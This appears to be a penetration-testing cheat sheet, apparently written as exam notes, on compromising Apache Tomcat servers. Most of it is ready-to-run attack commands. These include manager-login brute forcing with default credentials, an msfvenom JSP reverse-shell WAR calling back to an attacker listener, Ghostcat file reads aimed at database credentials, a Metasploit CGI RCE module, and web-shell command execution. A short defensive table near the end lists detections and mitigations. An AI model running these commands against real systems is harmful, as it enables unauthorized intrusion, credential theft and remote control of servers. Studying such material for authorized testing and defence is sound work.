# 🐈 TOmcat
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ APPS_HUB]]

 Apache Tomcat Attacks

> [!TLDR]
> **WHEN:** Target is running Apache Tomcat (commonly ports 8080, 8443, 8009, 8180).
>
> **FLOW:** ENUMERATE DEFAULT APPS → BRUTE FORCE MANAGER → UPLOAD WAR / EXPLOIT CVE → RCE
>
> **PRIMARY CHECKS:** `/manager/html`, `msfvenom java/jsp`, `CVE-2020-1938` (Ghostcat), `CVE-2019-0232` (CGI)
>
> **GOAL:** Achieve Remote Code Execution (RCE) via WAR file deployment through the manager interface, or exploit critical Tomcat vulnerabilities (Ghostcat, CGI) for unauthenticated access.

---

## 🎯 OBJECTIVE

Exploit the Apache Tomcat servlet container. Tomcat is heavily deployed in enterprise environments and often suffers from misconfigurations (default credentials, exposed manager interfaces) or critical CVEs. Gaining access to the `/manager/html` interface allows direct deployment of malicious `.war` files, resulting in immediate RCE.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Nmap service and version detection
nmap -sV -p 8080,8443,8009,8180 172.16.5.25

# AJP Protocol (Ghostcat) detection
nmap --script ajp-* -p 8009 172.16.5.25
```

## Manual

### Fingerprinting & Default App Enumeration

```bash
# Check HTTP headers for Tomcat signatures
curl -I http://172.16.5.25:8080/
# Look for: Server: Apache-Coyote/1.1 or Apache Tomcat

# Trigger error page for version extraction
curl -s http://172.16.5.25:8080/invalid | grep -oP 'Apache Tomcat/\K[0-9.]+'

# Enumerate default Tomcat applications
for app in /manager /host-manager /docs /examples /ROOT; do
    curl -s -o /dev/null -w "$app: %{http_code}\n" "http://172.16.5.25:8080$app/"
done
```

> [!CHECK]  
> **Look for:**
> - `/manager/html` returning `401 Unauthorized` (Manager exists, needs creds).
> - Port `8009` open (AJP protocol - vulnerable to Ghostcat if unpatched).
> - `/examples` or `/docs` exposing the exact Tomcat version.

---

# 🧭 02 — DECISION TREE

```text
                     TOMCAT IDENTIFIED
                          │
                          ▼
                 Manager Interface Accessible?
                 (/manager/html returns 401)
                          │
                         YES
                          │
                          ▼
                 Brute Force Credentials
                 (Hydra / Metasploit / Python)
                          │
                          ▼
                 Creds Found?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Deploy WAR File  Check for CVEs
              (msfvenom / JSP) (Ghostcat / CGI)
                    │           │
                    ▼           ▼
              Access Web Shell  Exploit Vulnerability
              (?cmd=id)             │
                    │               ▼
                    ▼           RCE Achieved
              SYSTEM / www-data
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Manager Interface Brute Force & WAR Upload

> [!WHEN]  
> `/manager/html` is accessible and requires authentication.

### CHECK
```bash
# Metasploit brute force
msfconsole -q
use auxiliary/scanner/http/tomcat_mgr_login
set RHOSTS 172.16.5.25
set RPORT 8080
run
```

### EXPLOIT
```bash
# 1. Generate malicious WAR file with JSP reverse shell
msfvenom -p java/jsp_shell_reverse_tcp LHOST=172.16.5.200 LPORT=4443 -f war -o backup.war

# 2. Start listener
nc -lvnp 4443

# 3. Access Manager Interface
# Navigate to http://172.16.5.25:8080/manager/html
# Login with discovered credentials (e.g., tomcat:admin)

# 4. Deploy WAR
# Scroll to "WAR file to deploy", select backup.war, click Deploy.

# 5. Trigger Reverse Shell
# Navigate to the deployed app to trigger the payload
curl http://172.16.5.25:8080/backup/
```

---

## Attack Vector 2 — CVE-2020-1938 (Ghostcat)

> [!WHEN]  
> Port 8009 (AJP) is open, and Tomcat version is < 9.0.31, < 8.5.51, or < 7.0.100. Allows unauthenticated Local File Inclusion (LFI) within the webapps directory.

### EXPLOIT
```bash
# Download Ghostcat PoC
wget https://raw.githubusercontent.com/YDHCUI/CNVD-2020-10487-Tomcat-Ajp-lfi/master/tomcat-ajp-lfi.py

# Read sensitive configuration files (e.g., web.xml)
python2.7 tomcat-ajp-lfi.py 172.16.5.25 -p 8009 -f WEB-INF/web.xml

# Read application properties (look for DB credentials)
python2.7 tomcat-ajp-lfi.py 172.16.5.25 -p 8009 -f WEB-INF/classes/application.properties
```
> [!WARNING]  
> Ghostcat is limited to reading files *within the webapps directory*. It cannot read `/etc/passwd` or system files.

---

## Attack Vector 3 — CVE-2019-0232 (Windows CGI RCE)

> [!WHEN]  
> Tomcat is running on **Windows**, CGI servlet is enabled with `enableCmdLineArguments=true`, and version is < 9.0.18.

### EXPLOIT
```bash
# 1. Fuzz for CGI batch files
ffuf -u "http://172.16.5.25:8080/cgi/FUZZ.bat" -w /usr/share/wordlists/dirb/common.txt

# 2. Metasploit Exploitation
msfconsole -q
use exploit/windows/http/tomcat_cgi_cmdlineargs
set RHOSTS 172.16.5.25
set TARGETURI /cgi/cmd.bat
set FORCEEXPLOIT true
run
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify RCE via JSP Web Shell
curl "http://172.16.5.25:8080/backup/cmd.jsp?cmd=id"
# Expected: uid=1001(tomcat) gid=1001(tomcat)

# Verify Ghostcat LFI
python2.7 tomcat-ajp-lfi.py 172.16.5.25 -p 8009 -f WEB-INF/web.xml | grep "xml version"
```

> [!SUCCESS]  
> Commands execute as the Tomcat service user, or sensitive application files are successfully disclosed.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> WAR deployments persist until undeployed. Ghostcat is read-only.

### Action
```bash
# Undeploy the malicious WAR via the manager interface
# OR delete the extracted directory from the webapps folder via the web shell:
curl "http://172.16.5.25:8080/backup/cmd.jsp?cmd=rm+-rf+/opt/tomcat/webapps/backup"
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
TOMCAT ATTACK CHAIN
│
├── Enumerate: Nmap (8080, 8009), curl /manager, /docs
├── Attack Surface:
│      ├── Manager Auth? → Brute Force (Hydra/MSF)
│      ├── Port 8009? → Ghostcat (CVE-2020-1938) LFI
│      └── Windows + CGI? → CVE-2019-0232 RCE
│
├── Manager Access Achieved:
│      └── msfvenom WAR → Deploy via /manager/html → Trigger Shell
│
└── RCE / Credential Extraction → Cleanup
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Payload |
|---|---|
| Version Fingerprint | `curl -s http://IP:8080/invalid \| grep -oP 'Tomcat/\K[0-9.]+'` |
| Manager Brute Force | `msf> use auxiliary/scanner/http/tomcat_mgr_login` |
| Generate WAR Shell | `msfvenom -p java/jsp_shell_reverse_tcp LHOST=IP LPORT=4443 -f war -o shell.war` |
| Ghostcat LFI | `python2.7 tomcat-ajp-lfi.py IP -p 8009 -f WEB-INF/web.xml` |
| CGI Exploit (MSF) | `msf> use exploit/windows/http/tomcat_cgi_cmdlineargs` |
| Default Creds | `tomcat:tomcat`, `admin:admin`, `manager:manager`, `tomcat:admin` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Manager Brute Force | High volume of `401 Unauthorized` to `/manager/html` | Restrict `/manager` access by IP (`RemoteAddrValve`); Enforce strong, unique credentials |
| WAR Upload | Deployment of unknown `.war` files | Remove Manager app if not needed; Implement Application Allowlisting |
| Ghostcat (AJP) | Unauthenticated requests to port 8009 | Upgrade Tomcat; Disable AJP connector if not used; Require AJP secret |
| CGI RCE | Execution of `.bat` files via `/cgi/` | Disable CGI servlet; Upgrade Tomcat; Set `enableCmdLineArguments=false` |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Tomcat is the gateway to the enterprise Java ecosystem.** The `/manager` interface is essentially an RCE backdoor if weak credentials are used. Always check port 8009 for Ghostcat, as it requires zero authentication and can leak database credentials from `WEB-INF/` properties files, often leading to full backend compromise without ever touching the web shell.

> [!TLDR]  
> **1. Enumerate (8080/8009) → 2. Brute Force Manager OR Exploit Ghostcat → 3. Upload WAR / Extract Configs → 4. RCE → 5. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ APPS_HUB]]  ·  Manual home → [[README]]

